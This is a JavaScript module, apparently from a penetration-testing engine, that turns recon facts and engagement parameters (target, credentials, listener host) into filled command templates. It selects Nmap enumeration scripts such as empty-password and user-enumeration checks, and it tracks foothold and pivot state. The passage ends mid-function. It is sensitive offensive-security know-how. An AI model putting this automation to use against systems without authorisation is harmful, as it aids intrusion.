/*!
 * obol engine - command.js
 * Command templating: build the {{token}} context from proven facts + engagement params,
 * fill a command template, and render an action's command variants. Faithful JS port of the
 * relevant parts of  (command_context / fill_template / fill_command).
 *
 * Browser adaptation: there is no Workspace. Callers pass a FactSet (OBOL.facts.FactSet) and
 * an engagement `params` object (target/domain/username/password/lhost/…). Facts-derived
 * tokens fill from proven facts; `extra` pins specific values and wins over both.
 */
(function (root) {
  'use strict';
  var OBOL = root.OBOL = root.OBOL || {};
  if (!OBOL.ports && typeof require === 'function') {
    try { require('./ports.js'); } catch (_e) {}
  }

  // These tokens deliberately contain authored shell syntax, rather than one argument.
  var EXPRESSION_TOKENS = { command: true, kerberos_command: true, sudo_command: true, gtfobins_sudo: true, gtfobins_suid: true, all_web_origins: true,
    abuse_groups_quoted: true, shares_readable_quoted: true, flag_inames_linux: true, flag_names_windows: true };
  var PATH_TOKENS = /(?:dir|file|path|list|script|binary|bin|archive|keyfile|export)$/i;
  var LIT_OPEN = '\x00OBOL_LBRACE\x00';
  var LIT_CLOSE = '\x00OBOL_RBRACE\x00';

  // POSIX shell single-quote quoting (equivalent of Python shlex.quote for our needs).
  function shellQuote(s) {
    s = String(s);
    if (s === '') return "''";
    if (/^[A-Za-z0-9_@%+=:,.\/-]+$/.test(s)) return s;
    return "'" + s.replace(/'/g, "'\\''") + "'";
  }

  var _B64_CHARS = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';
  function toBase64Utf8(str) {
    var utf8 = encodeURIComponent(String(str || '')).replace(/%([0-9A-F]{2})/g, function (_, p1) {
      return String.fromCharCode(parseInt(p1, 16));
    });
    var out = '', i = 0, len = utf8.length;
    while (i < len) {
      var c1 = utf8.charCodeAt(i++);
      var has2 = i < len, c2 = has2 ? utf8.charCodeAt(i++) : 0;
      var has3 = i < len, c3 = has3 ? utf8.charCodeAt(i++) : 0;
      var trip = (c1 << 16) | (c2 << 8) | c3;
      out += _B64_CHARS.charAt((trip >> 18) & 63)
        + _B64_CHARS.charAt((trip >> 12) & 63)
        + (has2 ? _B64_CHARS.charAt((trip >> 6) & 63) : '=')
        + (has3 ? _B64_CHARS.charAt(trip & 63) : '=');
    }
    return out;
  }

  function toBase64Utf16Le(str) {
    var s = String(str || ''), bytes = [];
    for (var i = 0; i < s.length; i++) {
      var code = s.charCodeAt(i);
      bytes.push(code & 0xff, (code >> 8) & 0xff);
    }
    var out = '';
    for (var j = 0; j < bytes.length; j += 3) {
      var c1 = bytes[j];
      var has2 = (j + 1) < bytes.length, c2 = has2 ? bytes[j + 1] : 0;
      var has3 = (j + 2) < bytes.length, c3 = has3 ? bytes[j + 2] : 0;
      var trip = (c1 << 16) | (c2 << 8) | c3;
      out += _B64_CHARS.charAt((trip >> 18) & 63)
        + _B64_CHARS.charAt((trip >> 12) & 63)
        + (has2 ? _B64_CHARS.charAt((trip >> 6) & 63) : '=')
        + (has3 ? _B64_CHARS.charAt(trip & 63) : '=');
    }
    return out;
  }

  function firstVal(facts, kind) {
    if (!facts) return null;
    if (typeof facts.values === 'function') {
      var v = facts.values(kind);
      return v && v.length ? v[0] : null;
    }
    var list = facts.facts || (Array.isArray(facts) ? facts : []);
    for (var i = 0; i < list.length; i++) {
      if (list[i] && (list[i].kind === kind || list[i].k === kind)) {
        return (list[i].value !== undefined) ? list[i].value : list[i].v;
      }
    }
    return null;
  }

  function isMultiOrKnownHost(list, targetScope) {
    if (!targetScope || !list || !list.length) return false;
    var hostScopes = {};
    var count = 0;
    for (var i = 0; i < list.length; i++) {
      var f = list[i];
      if (!f || !f.scope) continue;
      if (f.scope === targetScope) return true;
      if (f.scope.indexOf('host:') === 0 && f.scope !== 'host:target') {
        if (!hostScopes[f.scope]) {
          hostScopes[f.scope] = true;
          count++;
          if (count > 1) return true;
        }
      }
    }
    return false;
  }

  function scopedValues(facts, kind, targetIp) {
    if (!facts) return [];
    var list = (facts && facts.facts) || (Array.isArray(facts) ? facts : []);
    if (targetIp && list.length) {
      var targetScope = 'host:' + targetIp;
      var hostMatches = [];
      var genericMatches = [];
      for (var i = 0; i < list.length; i++) {
        var f = list[i];
        if (!f) continue;
        var k = f.kind || f.k || '';
        if (k !== kind) continue;
        if (f.state && OBOL.facts && f.state !== OBOL.facts.ProofState.SUPPORTED && f.state !== 'supported') continue;
        var val = f.value !== undefined ? f.value : f.v;
        if (f.scope === targetScope) {
          hostMatches.push(val);
        } else if (!f.scope || f.scope === 'global' || f.scope === 'host:target' || f.scope.indexOf('host:') !== 0) {
          genericMatches.push(val);
        }
      }
      if (hostMatches.length) return hostMatches;
      if (isMultiOrKnownHost(list, targetScope)) return genericMatches;
    }
    if (typeof facts.values === 'function') {
      return facts.values(kind);
    }
    var out = [];
    for (var j = 0; j < list.length; j++) {
      var fj = list[j];
      if (!fj) continue;
      var kj = fj.kind || fj.k || '';
      if (kj !== kind) continue;
      if (fj.state && OBOL.facts && fj.state !== OBOL.facts.ProofState.SUPPORTED && fj.state !== 'supported') continue;
      out.push(fj.value !== undefined ? fj.value : fj.v);
    }
    return out;
  }

  // Open ports as sorted numbers, from port:NNN facts (recon output).
  var _openPortsCache = typeof WeakMap !== 'undefined' ? new WeakMap() : null;
  function openPorts(facts, targetIp) {
    var ports = [];
    if (!facts) return ports;
    var list = (facts && facts.facts) || (Array.isArray(facts) ? facts : []);
    var opKey = String(targetIp || '');
    var opEntry = (_openPortsCache && typeof facts === 'object') ? _openPortsCache.get(facts) : null;
    if (opEntry && opEntry.len === list.length && opEntry.byTgt[opKey]) {
      return opEntry.byTgt[opKey].slice();
    }
    var targetScope = targetIp ? ('host:' + targetIp) : '';
    var strictScope = isMultiOrKnownHost(list, targetScope);
    if (!strictScope && targetScope) {
      for (var s = 0; s < list.length; s++) {
        var fs = list[s];
        if (!fs) continue;
        var ks = fs.kind || fs.k || '';
        if (fs.scope === targetScope && ks.indexOf('port:') === 0) {
          strictScope = true;
          break;
        }
      }
    }
    for (var i = 0; i < list.length; i++) {
      var f = list[i];
      if (!f) continue;
      if (f.state && OBOL.facts && f.state !== OBOL.facts.ProofState.SUPPORTED && f.state !== 'supported') continue;
      if (strictScope && f.scope && f.scope.indexOf('host:') === 0 && f.scope !== 'host:target' && f.scope !== targetScope) continue;
      var k = f.kind || f.k || '';
      if (k.indexOf('port:') === 0) {
        var n = parseInt(k.split(':')[1], 10);
        if (!isNaN(n)) ports.push(n);
      }
    }
    // also honor a ports.open summary fact carrying a list
    var summaries = scopedValues(facts, 'ports.open', targetIp);
    var summary = summaries && summaries[0] ? summaries[0] : (strictScope ? null : firstVal(facts, 'ports.open'));
    if (summary && Array.isArray(summary.ports)) {
      summary.ports.forEach(function (p) { var n = parseInt(p, 10); if (!isNaN(n)) ports.push(n); });
    }
    var hasLoopbackFoothold = false;
    var hasPivot = false;
    for (var lfi = 0; lfi < list.length; lfi++) {
      var lff = list[lfi];
      if (!lff || (lff.state && OBOL.facts && lff.state !== OBOL.facts.ProofState.SUPPORTED && lff.state !== 'supported')) continue;
      if (strictScope && lff.scope && lff.scope.indexOf('host:') === 0 && lff.scope !== 'host:target' && lff.scope !== targetScope) continue;
      var lfk = lff.kind || lff.k || '';
      if (lfk === 'foothold.linux' || lfk === 'foothold.windows' || lfk === 'pivot.ports' || lfk === 'pivot.tunnel_active' || lfk === 'pivot.active') {
        hasLoopbackFoothold = true;
      }
      if (lfk === 'pivot.ports' || lfk === 'pivot.tunnel_active' || lfk === 'pivot.active') {
        hasPivot = true;
      }
    }
    if (hasLoopbackFoothold) {
      var PIVOT_LISTENER_PORTS = { 22: 1, 80: 1, 443: 1, 445: 1, 1433: 1, 1521: 1, 3306: 1, 3389: 1, 5432: 1, 5900: 1, 5985: 1, 5986: 1, 6379: 1, 8000: 1, 8080: 1, 8443: 1, 27017: 1 };
      function _allowLoopbackPort(n, kind) {
        if (!(n >= 1 && n <= 65535)) return false;
        if (kind === 'pivot.ports') return true;
        return !!(hasPivot && PIVOT_LISTENER_PORTS[n]);
      }
      for (var lpi = 0; lpi < list.length; lpi++) {
        var lpf = list[lpi];
        if (!lpf || (lpf.state && OBOL.facts && lpf.state !== OBOL.facts.ProofState.SUPPORTED && lpf.state !== 'supported')) continue;
        if (strictScope && lpf.scope && lpf.scope.indexOf('host:') === 0 && lpf.scope !== 'host:target' && lpf.scope !== targetScope) continue;
        var lpk = lpf.kind || lpf.k || '';
        if (lpk !== 'scan.local.listeners' && lpk !== 'pivot.ports') continue;
        var lpv = lpf.value || {};
        var lpArr = Array.isArray(lpv.ports) ? lpv.ports : [];
        for (var lpj = 0; lpj < lpArr.length; lpj++) {
          var lpn = parseInt(lpArr[lpj] && typeof lpArr[lpj] === 'object' ? lpArr[lpj].port : lpArr[lpj], 10);
          if (_allowLoopbackPort(lpn, lpk)) ports.push(lpn);
        }
        if (Array.isArray(lpv.forwards)) {
          for (var lpfw = 0; lpfw < lpv.forwards.length; lpfw++) {
            var fw = lpv.forwards[lpfw] || {};
            var fwp = parseInt(fw.rport || fw.remotePort || fw.port || fw.lport, 10);
            if (_allowLoopbackPort(fwp, lpk)) ports.push(fwp);
          }
        }
        var lps = parseInt(lpv.port, 10);
        if (_allowLoopbackPort(lps, lpk)) ports.push(lps);
      }
    }
    ports = ports.filter(function (v, i, a) { return a.indexOf(v) === i; });
    ports.sort(function (a, b) { return a - b; });
    if (_openPortsCache && typeof facts === 'object') {
      if (!opEntry || opEntry.len !== list.length) {
        opEntry = { len: list.length, byTgt: Object.create(null) };
        _openPortsCache.set(facts, opEntry);
      }
      opEntry.byTgt[opKey] = ports.slice();
    }
    return ports;
  }

  function buildNmapNseScripts(portsInput, facts) {
    var portNums = [];
    if (Array.isArray(portsInput)) {
      portNums = portsInput.map(function (p) { return parseInt(p, 10); }).filter(function (n) { return !isNaN(n); });
    } else if (portsInput) {
      portNums = String(portsInput).split(/[,\s]+/).map(function (p) { return parseInt(p, 10); }).filter(function (n) { return !isNaN(n); });
    }
    var pMap = {};
    portNums.forEach(function (n) { pMap[n] = true; });
    var scripts = [], seen = {};
    function add(list) {
      list.forEach(function (s) {
        if (!seen[s]) { seen[s] = true; scripts.push(s); }
      });
    }
    var hasFact = function (k) { return !!(facts && typeof facts.has === 'function' && facts.has(k)); };
    if (pMap[21] || hasFact('ftp.reachable') || hasFact('service.ftp')) {
      add(['ftp-anon', 'ftp-syst']);
    }
    if (pMap[22] || pMap[2222] || hasFact('ssh.reachable') || hasFact('service.ssh')) {
      add(['ssh-auth-methods', 'ssh2-enum-algos']);
    }
    if (pMap[25] || pMap[465] || pMap[587] || hasFact('smtp.reachable') || hasFact('service.smtp')) {
      add(['smtp-commands', 'smtp-enum-users', 'smtp-ntlm-info']);
    }
    if (pMap[53] || hasFact('dns.reachable') || hasFact('service.dns')) {
      add(['dns-nsid', 'dns-recursion']);
    }
    var isAero = hasFact('aerospike.reachable') || hasFact('service.aerospike') || hasFact('vuln.aerospike');
    var hasHttpPort = pMap[80] || pMap[81] || pMap[443] || pMap[591] || (pMap[3000] && !isAero) || pMap[5000] || pMap[8000] || pMap[8008] || pMap[8080] || pMap[8081] || pMap[8443] || pMap[8888] || pMap[9000] || pMap[9090] || pMap[10000] || hasFact('http.reachable') || hasFact('service.http');
    if (hasHttpPort) {
      add(['http-enum', 'http-headers', 'http-methods', 'http-git', 'http-title', 'http-ntlm-info']);
    }
    if (pMap[1978] || pMap[3000] || pMap[3001] || pMap[3003]) {
      add(['banner']);
    }
    if (pMap[111] || pMap[2049] || hasFact('nfs.reachable') || hasFact('service.nfs') || hasFact('service.rpcbind')) {
      add(['nfs-ls', 'nfs-showmount', 'nfs-statfs', 'rpcinfo']);
    }
    if (pMap[135] || hasFact('service.msrpc')) {
      add(['msrpc-enum']);
    }
    if (pMap[139] || pMap[445] || hasFact('smb.reachable') || hasFact('service.smb') || hasFact('smb.smbv1')) {
      add(['smb-os-discovery', 'smb-enum-shares', 'smb-enum-users', 'smb-protocols', 'smb-security-mode']);
    }
    if (pMap[389] || pMap[636] || pMap[3268] || pMap[3269] || hasFact('ldap.reachable') || hasFact('service.ldap')) {
      add(['ldap-rootdse']);
    }
    if (pMap[873] || hasFact('rsync.reachable') || hasFact('service.rsync')) {
      add(['rsync-list-modules']);
    }
    if (pMap[1433] || hasFact('mssql.reachable') || hasFact('service.mssql')) {
      add(['ms-sql-info', 'ms-sql-ntlm-info', 'ms-sql-empty-password']);
    }
    if (pMap[1521] || hasFact('service.oracle')) {
      add(['oracle-tns-version']);
    }
    if (pMap[3306] || pMap[3307] || hasFact('mysql.reachable') || hasFact('service.mysql')) {
      add(['mysql-info', 'mysql-empty-password', 'mysql-variables']);
    }
    if (pMap[3389] || hasFact('rdp.reachable') || hasFact('service.rdp')) {
      add(['rdp-ntlm-info', 'rdp-enum-encryption']);
    }
    if (pMap[5432] || hasFact('postgres.reachable') || hasFact('service.postgresql')) {
      add(['ssl-cert']);
    }
    if (pMap[5900] || pMap[5901] || hasFact('vnc.reachable') || hasFact('service.vnc')) {
      add(['vnc-info']);
    }
    if (pMap[5985] || pMap[5986] || hasFact('winrm.reachable') || hasFact('service.winrm')) {
      add(['http-ntlm-info']);
    }
    if (pMap[6379] || hasFact('redis.reachable') || hasFact('service.redis')) {
      add(['redis-info']);
    }
    if (pMap[11211] || hasFact('memcached.open') || hasFact('service.memcached')) {
      add(['memcached-info']);
    }
    if (pMap[27017] || hasFact('mongo.reachable') || hasFact('service.mongodb')) {
      add(['mongodb-info', 'mongodb-databases']);
    }
    return scripts.length ? scripts.join(',') : 'default,safe';
  }

  // Map obol engagement params to the base token context (ws.inputs analog).
  function paramsToInputs(params) {
    params = params || {};
    var ctx = {};
    Object.keys(params).forEach(function (k) {
      if (k.charAt(0) === '_') return;
      if (k === 'http_port' && params._stagingHttpPort) return;
      var v = params[k];
      if (v === null || v === undefined || v === '') return;
      if ((k === 'domain' || k === 'target_domain') && String(v).trim() === '.') return;
      ctx[k] = v;
    });
    // common aliases obol uses
    if (params.username && !ctx.user) ctx.user = params.username;
    if (params.target && !ctx.target) ctx.target = params.target;
    if (params.rhost && !ctx.target) ctx.target = params.rhost;
    return ctx;
  }

  var WEB_PORT_PRIORITY = [80, 443, 81, 8000, 8080, 8443, 7443, 8083, 8888, 3000, 5000, 8008, 8081, 8082, 8880, 9000, 9090, 10000, 20000];
  var NON_WEB_HTTP_PORTS = { 593: 1, 5985: 1, 5986: 1, 47001: 1, 5060: 1, 5080: 1, 5066: 1 };
  var NON_WEB_WIRE_SVC_RE = /^(?:websocket|sip(?:-proxy)?|freeswitch-event|wsman|wsmans|httpapi|msrpc|ncacn[_-]?http|ldap|ldaps|ms-sql-s|smb|microsoft-ds|netbios-ssn)$/i;
  var NON_WEB_TLS_VHOST_PORTS = { 21: 1, 22: 1, 25: 1, 110: 1, 143: 1, 389: 1, 465: 1, 587: 1, 593: 1, 636: 1, 993: 1, 995: 1, 1433: 1, 2525: 1, 3268: 1, 3269: 1, 3306: 1, 3389: 1, 5432: 1, 5900: 1, 5985: 1, 5986: 1, 6379: 1, 27017: 1, 47001: 1 };
  var NON_WEB_TLS_SVC_RE = /^(?:ftp|ftps|smtp|smtps|submission|pop3s?|imaps?|mysql|mariadb|ms-sql-s|postgresql|postgres|vnc|rfb|ms-wbt-server|rdp|ssh|ldaps?|globalcatLDAP(?:ssl)?|winrm|wsman|httpapi|msrpc|mongodb|redis)$/i;

  function _extractCertCnHost(raw) {
    var s = String(raw || '').trim();
    if (!s) return '';
    var cnM = /(?:commonName|CN)\s*=\s*([^\/\r\n,]+)/i.exec(s);
    return cnM ? cnM[1].trim() : s;
  }

  function _isPoisonVhostOrCertHost(rawHost, strictTls) {
    var s = _extractCertCnHost(rawHost).replace(/^\*\./, '').replace(/\.$/, '').trim();
    if (!s) return true;
    if (/[\s(),_@]/.test(s)) return true;
    var low = s.toLowerCase();
    if (low === 'localhost' || /^\d{1,3}(?:\.\d{1,3}){3}$/.test(low)) return true;
    if (/^apache|^my_company|(?:^|\.)example\.(?:com|org|net|edu)$|^mysql[_-]server|^ssl[_-]self[_-]signed|^cloudbase-init/i.test(low)) return true;
    if (strictTls) {
      var pc = (root.OBOL && root.OBOL._parserCommon) || {};
      if (pc._isPoisonSslCertHost && pc._isPoisonSslCertHost(s)) return true;
    }
    return false;
  }

  function _normalizeOrigin(scheme, host, port) {
    var sc = String(scheme || '').toLowerCase().replace(/:\/\/$/, '');
    var p = parseInt(port, 10);
    if (!sc) sc = (p === 443 || p === 8443 || p === 7443) ? 'https' : 'http';
    if (!p || isNaN(p)) p = (sc === 'https') ? 443 : 80;
    var h = String(host || '').trim().replace(/^\[|\]$/g, '');
    if (!h) return '';
    var stdPort = (sc === 'http' && p === 80) || (sc === 'https' && p === 443);
    var hostOut = (h.indexOf(':') >= 0 && h.indexOf('.') < 0) ? ('[' + h + ']') : h;
    return sc + '://' + hostOut + (stdPort ? '' : (':' + p));
  }

  function _parseUrlOrigin(u, fallbackHost) {
    var m = String(u || '').trim().match(/^(https?):\/\/([^\/:\s'"]+)(?::(\d+))?/i);
    if (!m) return null;
    var sc = m[1].toLowerCase();
    var h = m[2] || fallbackHost || '';
    var p = m[3] ? parseInt(m[3], 10) : (sc === 'https' ? 443 : 80);
    if (NON_WEB_HTTP_PORTS[p]) return null;
    return { scheme: sc, host: h, port: p, origin: _normalizeOrigin(sc, h, p) };
  }

  function webOrigins(facts, opts) {
    opts = opts || {};
    var factArr = [];
    if (facts && facts._resolvedContext && Array.isArray(facts._resolvedContext.allScopedFacts)) {
      factArr = facts._resolvedContext.allScopedFacts;
    } else if (facts && Array.isArray(facts.facts)) {
      factArr = facts.facts;
    } else if (Array.isArray(facts)) {
      factArr = facts;
    }
    var tgtIp = String(opts.target || (opts.params && opts.params.target) || (facts && facts.context && facts.context.target) || '').trim();
    if (!tgtIp) {
      for (var fi = 0; fi < factArr.length; fi++) {
        var fsc = factArr[fi] && factArr[fi].scope;
        if (fsc && fsc.indexOf('host:') === 0) { tgtIp = fsc.slice(5); break; }
      }
    }
    var hostAddr = tgtIp || String(opts.defaultHost || '127.0.0.1').trim() || '127.0.0.1';
    function vals(kind) {
      if (facts && typeof facts.values === 'function') return facts.values(kind) || [];
      return scopedValues(facts, kind, tgtIp);
    }
    var tlsPorts = { 443: true, 8443: true, 7443: true, 8083: true, 20000: true };
    var explicitPlainPorts = {};
    var discoveredPorts = {};
    var nonWebPorts = {};
    vals('tls.info').concat(vals('ssl.cert')).forEach(function (v) {
      var tp = v && v.port ? parseInt(v.port, 10) : 0;
      if (tp && !NON_WEB_HTTP_PORTS[tp] && !NON_WEB_TLS_VHOST_PORTS[tp]) tlsPorts[tp] = true;
    });
    vals('ports.open').forEach(function (v) {
      if (!v) return;
      var entries = Array.isArray(v.ports) ? v.ports : (Array.isArray(v.entries) ? v.entries : [v]);
      entries.forEach(function (e) {
        if (!e || typeof e !== 'object') return;
        var ep = parseInt(e.port, 10);
        if (!ep || isNaN(ep) || NON_WEB_HTTP_PORTS[ep] || (e.proto && String(e.proto).toLowerCase() === 'udp')) return;
        var svc = String(e.service || e.name || e.product || '').toLowerCase().replace(/\?$/, '');
        if (NON_WEB_WIRE_SVC_RE.test(svc)) { nonWebPorts[ep] = true; return; }
        if (/ssl|https|tls/.test(svc) || e.tls || e.ssl) tlsPorts[ep] = true;
        else if ((ep === 8083 && /vesta|hestia|us-srv/.test(svc)) || (ep === 20000 && /usermin|miniserv|dnp/.test(svc))) tlsPorts[ep] = true;
        if ((WEB_PORT_PRIORITY.indexOf(ep) >= 0 || /^ssl\/.*https/i.test(svc) || /https?|http-alt|http-proxy|werkzeug|gunicorn|uvicorn|jetty|tomcat|nginx|apache|iis|lighttpd|caddy|miniserv|vesta|hestia/.test(svc))
          && !/wsman|winrm|upnp|ssdp|msrpc|ncacn|websocket|sip/.test(svc)) {
          discoveredPorts[ep] = true;
        }
      });
    });
    for (var fai0 = 0; fai0 < factArr.length; fai0++) {
      var pfn = factArr[fai0];
      var pm0 = (pfn && pfn.state === 'supported') ? /^port:(\d+)$/.exec(pfn.kind || '') : null;
      if (!pm0) continue;
      if (tgtIp && pfn.scope && pfn.scope !== ('host:' + tgtIp) && pfn.scope !== 'host:target') continue;
      var pfNum0 = parseInt(pm0[1], 10);
      var pfSvc0 = pfn.value && String(pfn.value.service || pfn.value.name || '').toLowerCase().replace(/\?$/, '');
      if (pfNum0 && NON_WEB_WIRE_SVC_RE.test(pfSvc0)) nonWebPorts[pfNum0] = true;
    }
    var openP = openPorts(facts, tgtIp);
    for (var opi = 0; opi < openP.length; opi++) {
      var opNum = parseInt(openP[opi], 10);
      if (opNum && !NON_WEB_HTTP_PORTS[opNum] && !nonWebPorts[opNum] && WEB_PORT_PRIORITY.indexOf(opNum) >= 0) {
        discoveredPorts[opNum] = true;
      }
    }
    for (var wpi = 0; wpi < WEB_PORT_PRIORITY.length; wpi++) {
      var candP = WEB_PORT_PRIORITY[wpi];
      if (!NON_WEB_HTTP_PORTS[candP] && !nonWebPorts[candP] && facts && typeof facts.has === 'function' && facts.has('port:' + candP)) {
        discoveredPorts[candP] = true;
      }
    }
    for (var fai = 0; fai < factArr.length; fai++) {
      var pf = factArr[fai];
      var pm = (pf && pf.state === 'supported') ? /^port:(\d+)$/.exec(pf.kind || '') : null;
      if (!pm) continue;
      if (tgtIp && pf.scope && pf.scope !== ('host:' + tgtIp) && pf.scope !== 'host:target') continue;
      var pfNum = parseInt(pm[1], 10);
      if (!pfNum || NON_WEB_HTTP_PORTS[pfNum] || nonWebPorts[pfNum] || !pf.value || typeof pf.value !== 'object') continue;
      var pfSvc = String(pf.value.service || pf.value.name || pf.value.product || '').toLowerCase().replace(/\?$/, '');
      if (/ssl|https|tls/.test(pfSvc) || pf.value.tls || pf.value.ssl) tlsPorts[pfNum] = true;
      else if ((pfNum === 8083 && /vesta|hestia|us-srv/.test(pfSvc)) || (pfNum === 20000 && /usermin|miniserv|dnp/.test(pfSvc))) tlsPorts[pfNum] = true;
      if ((/^ssl\/.*https/i.test(pfSvc) || /https?|http-alt|http-proxy|werkzeug|gunicorn|uvicorn|jetty|tomcat|nginx|apache|iis|lighttpd|caddy|miniserv|vesta|hestia/.test(pfSvc))
        && !/wsman|winrm|upnp|ssdp|msrpc|ncacn|websocket|sip/.test(pfSvc)) {
        discoveredPorts[pfNum] = true;
      }
    }
    vals('https.reachable').concat(vals('service.https')).forEach(function (v) {
      if (v && v.port) tlsPorts[parseInt(v.port, 10)] = true;
    });
    var webEvidence = vals('http.reachable').concat(vals('https.reachable')).concat(vals('service.http')).concat(vals('service.https'))
      .concat(vals('web.server')).concat(vals('http.response')).concat(vals('http.headers')).concat(vals('http.redirect'))
      .concat(vals('web.login_form')).concat(vals('web.tech')).concat(vals('web.parameterized'));
    var extraOrigins = [];
    webEvidence.forEach(function (v) {
      if (!v || typeof v !== 'object') return;
      if (v.scheme && String(v.scheme).toLowerCase() === 'https' && v.port) tlsPorts[parseInt(v.port, 10)] = true;
      else if (v.scheme && String(v.scheme).toLowerCase() === 'http' && v.port && v.ssl !== true && v.tls !== true && !/^(?:8083|20000)$/.test(String(v.port))) {
        explicitPlainPorts[parseInt(v.port, 10)] = true;
      }
      if (v.port) {
        var vp = parseInt(v.port, 10);
        if (vp && !NON_WEB_HTTP_PORTS[vp] && !nonWebPorts[vp]) discoveredPorts[vp] = true;
      }
      var uStr = v.origin || v.base_url || v.url || v.location || v.target || v.to || '';
      if (uStr) {
        var parsed = _parseUrlOrigin(uStr, hostAddr);
        if (parsed) {
          if (parsed.scheme === 'https') tlsPorts[parsed.port] = true;
          else if (parsed.scheme === 'http' && !explicitPlainPorts[parsed.port] && parsed.port !== 8083 && parsed.port !== 20000) delete tlsPorts[parsed.port];
          discoveredPorts[parsed.port] = true;
          if (parsed.host && parsed.host.toLowerCase() !== hostAddr.toLowerCase() && parsed.host.indexOf('.') > 0) {
            extraOrigins.push(parsed);
          }
        }
      }
    });
    if (!Object.keys(discoveredPorts).length && ((facts && typeof facts.has === 'function' && facts.has('http.reachable')) || webEvidence.length > 0)) {
      discoveredPorts[80] = true;
    }
    var portNums = Object.keys(discoveredPorts).map(function (k) { return parseInt(k, 10); }).filter(function (n) { return n > 0; });
    portNums.sort(function (a, b) {
      var ia = WEB_PORT_PRIORITY.indexOf(a), ib = WEB_PORT_PRIORITY.indexOf(b);
      if (ia >= 0 && ib >= 0) return ia - ib;
      if (ia >= 0) return -1;
      if (ib >= 0) return 1;
      return a - b;
    });
    var all = [], seenOrigin = {};
    function pushOrigin(sc, h, p) {
      var orig = _normalizeOrigin(sc, h, p);
      if (!orig) return;
      var key = orig.toLowerCase();
      if (seenOrigin[key]) return;
      seenOrigin[key] = true;
      all.push({ origin: orig, scheme: sc, host: h, port: p, mapped: false });
    }
    portNums.forEach(function (p) {
      var sc = tlsPorts[p] ? 'https' : 'http';
      pushOrigin(sc, hostAddr, p);
    });
    extraOrigins.forEach(function (eo) {
      pushOrigin(eo.scheme, eo.host, eo.port);
    });
    var baseVhostDom = '';
    var adDoms = vals('ad.domain_known');
    for (var adi = 0; adi < adDoms.length; adi++) {
      var adDomName = adDoms[adi] && (adDoms[adi].name || adDoms[adi].domain);
      if (adDomName) { baseVhostDom = String(adDomName).trim(); break; }
    }
    if (!baseVhostDom) {
      var hDomVals = vals('host.domain').concat(vals('dns.zone'));
      for (var hdv = 0; hdv < hDomVals.length; hdv++) {
        var hdStr = hDomVals[hdv] && (hDomVals[hdv].domain || hDomVals[hdv].name || hDomVals[hdv].zone);
        if (hdStr) { baseVhostDom = String(hdStr).trim().replace(/\.+$/, ''); break; }
      }
    }
    if (!baseVhostDom) {
      var fqVals0 = vals('host.fqdn');
      for (var fqi = 0; fqi < fqVals0.length; fqi++) {
        var fqs0 = String((fqVals0[fqi] && (fqVals0[fqi].fqdn || fqVals0[fqi].name)) || '').trim();
        var fqp0 = fqs0.split('.');
        if (fqp0.length >= 3) { baseVhostDom = fqp0.slice(1).join('.'); break; }
        if (fqp0.length === 2 && !/^\d+$/.test(fqp0[0]) && /^[a-z]{2,}$/i.test(fqp0[1])) { baseVhostDom = fqs0; break; }
      }
    }
    if (!baseVhostDom) {
      for (var eoi = 0; eoi < extraOrigins.length; eoi++) {
        var eoh = String((extraOrigins[eoi] && extraOrigins[eoi].host) || '').trim();
        if (!eoh || /^(?:\d{1,3}\.){3}\d{1,3}$/.test(eoh) || eoh.indexOf(':') >= 0) continue;
        var eop = eoh.split('.');
        if (eop.length >= 3) { baseVhostDom = eop.slice(1).join('.'); break; }
        if (eop.length === 2 && !/^\d+$/.test(eop[0]) && /^[a-z]{2,}$/i.test(eop[1])) { baseVhostDom = eoh; break; }
      }
    }
    if (!baseVhostDom && opts.params && opts.params.domain) baseVhostDom = String(opts.params.domain).trim();
    factArr.forEach(function (f) {
      if (!f || f.state === 'refuted' || f.kind !== 'web.vhost') return;
      if (tgtIp && f.scope && f.scope.indexOf('host:') === 0 && f.scope.slice(5) !== tgtIp) return;
      var v = f.value;
      if (!v || typeof v !== 'object') return;
      var srcM = /Host\s*:\s*['"]?FUZZ\.([A-Za-z0-9.-]+)/i.exec(String(f.source || ''));
      var qualDom = (srcM && srcM[1] ? srcM[1].replace(/\.+$/, '') : '') || baseVhostDom;
      var rawList = [];
      if (Array.isArray(v.vhosts)) {
        for (var vi = 0; vi < v.vhosts.length; vi++) {
          var el = v.vhosts[vi];
          rawList.push(el && typeof el === 'object' ? (el.vhost || el.hostname || el.domain || el.name || '') : el);
        }
      }
      var sing = v.vhost || v.hostname || v.domain || v.name || '';
      if (sing) rawList.push(sing);
      var vp = parseInt(v.port, 10) || (portNums[0] || 80);
      if (NON_WEB_HTTP_PORTS[vp]) return;
      var vsc = v.scheme ? String(v.scheme).toLowerCase() : (tlsPorts[vp] ? 'https' : 'http');
      for (var rli = 0; rli < rawList.length; rli++) {
        var vh = String(rawList[rli] || '').trim().replace(/^['"]+|['"]+$/g, '');
        if (!vh) continue;
        var vhp = _parseUrlOrigin(vh, hostAddr);
        if (vhp && vhp.host && vhp.host.indexOf('.') > 0) {
          pushOrigin(vhp.scheme, vhp.host, vhp.port);
          continue;
        }
        vh = vh.replace(/:\d+$/, '');
        if (vh.indexOf('.') < 0 && qualDom) {
          vh = vh + '.' + qualDom.replace(/^\.+|\.+$/g, '');
        }
        if (vh.indexOf('.') < 0) continue;
        pushOrigin(vsc, vh, vp);
      }
    });
    function markByParsed(parsed) {
      if (!parsed) return false;
      var hit = false;
      var normLow = parsed.origin.toLowerCase();
      all.forEach(function (item) {
        if (item.origin.toLowerCase() === normLow) { item.mapped = true; hit = true; }
        else if (item.port === parsed.port && (!parsed.host || parsed.host.toLowerCase() === hostAddr.toLowerCase()) && item.host.toLowerCase() === hostAddr.toLowerCase()) {
          item.mapped = true; hit = true;
        }
      });
      return hit;
    }
    function markByPort(portNum) {
      var p = parseInt(portNum, 10);
      if (!p || isNaN(p)) return false;
      var hit = false;
      all.forEach(function (item) {
        if (item.port === p && item.host.toLowerCase() === hostAddr.toLowerCase()) {
          item.mapped = true; hit = true;
        }
      });
      return hit;
    }
    factArr.forEach(function (f) {
      if (!f || f.state === 'refuted' || f.kind !== 'web.content_map') return;
      if (tgtIp && f.scope && f.scope.indexOf('host:') === 0 && f.scope.slice(5) !== tgtIp) return;
      var v = f.value || {};
      var matched = false;
      if (v.origin || v.url || v.base_url) {
        if (markByParsed(_parseUrlOrigin(v.origin || v.url || v.base_url, hostAddr))) matched = true;
      }
      if (v.port && markByPort(v.port)) matched = true;
      if (!matched && f.source) {
        var sm = String(f.source).match(/https?:\/\/[^\s/'"]+/i);
